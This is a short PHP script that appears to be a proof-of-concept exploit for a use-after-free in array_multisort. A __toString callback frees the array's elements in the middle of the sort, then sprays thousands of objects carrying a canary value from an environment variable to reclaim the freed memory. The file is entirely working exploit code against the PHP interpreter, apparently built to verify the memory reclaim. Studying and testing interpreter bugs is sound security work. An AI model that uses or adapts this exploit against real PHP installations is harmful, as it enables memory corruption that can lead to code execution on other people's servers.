<?php
error_reporting(0);
gc_disable();
register_shutdown_function(function() { exit(0); });

$canary_hex = getenv('RECLAIM_CANARY');
if ($canary_hex === false) exit(1);

class Fake {
    public $pad;
    function __toString() { return "x"; }
}

class Evil {
    public $arr_ref;
    public static bool $freed = false;
    public static array $spray = [];

    function __toString() {
        if (!self::$freed && $this->arr_ref !== null) {
            self::$freed = true;

            $GLOBALS['_keepalive'] = $this;

            $canary_bin = hex2bin(getenv('RECLAIM_CANARY'));
            $canary_bin = str_pad($canary_bin, 8, "\x00");
            $canary_int = unpack("q", substr($canary_bin, 0, 8))[1];

            self::$spray = array_fill(0, 4000, null);

            for ($k = 9; $k >= 0; $k--) {
                $GLOBALS['a'][$k] = null;
            }

            for ($i = 0; $i < 4000; $i++) {
                $f = new Fake();
                $f->pad = $canary_int;
                self::$spray[$i] = $f;
            }
        }
        return "x";
    }
}

$a = [];
for ($i = 0; $i < 10; $i++) {
    $o = new Evil();
    $o->arr_ref = true;
    $a[] = $o;
}
unset($o);
$GLOBALS['a'] = &$a;
array_multisort($a, SORT_STRING);
echo "done\n";
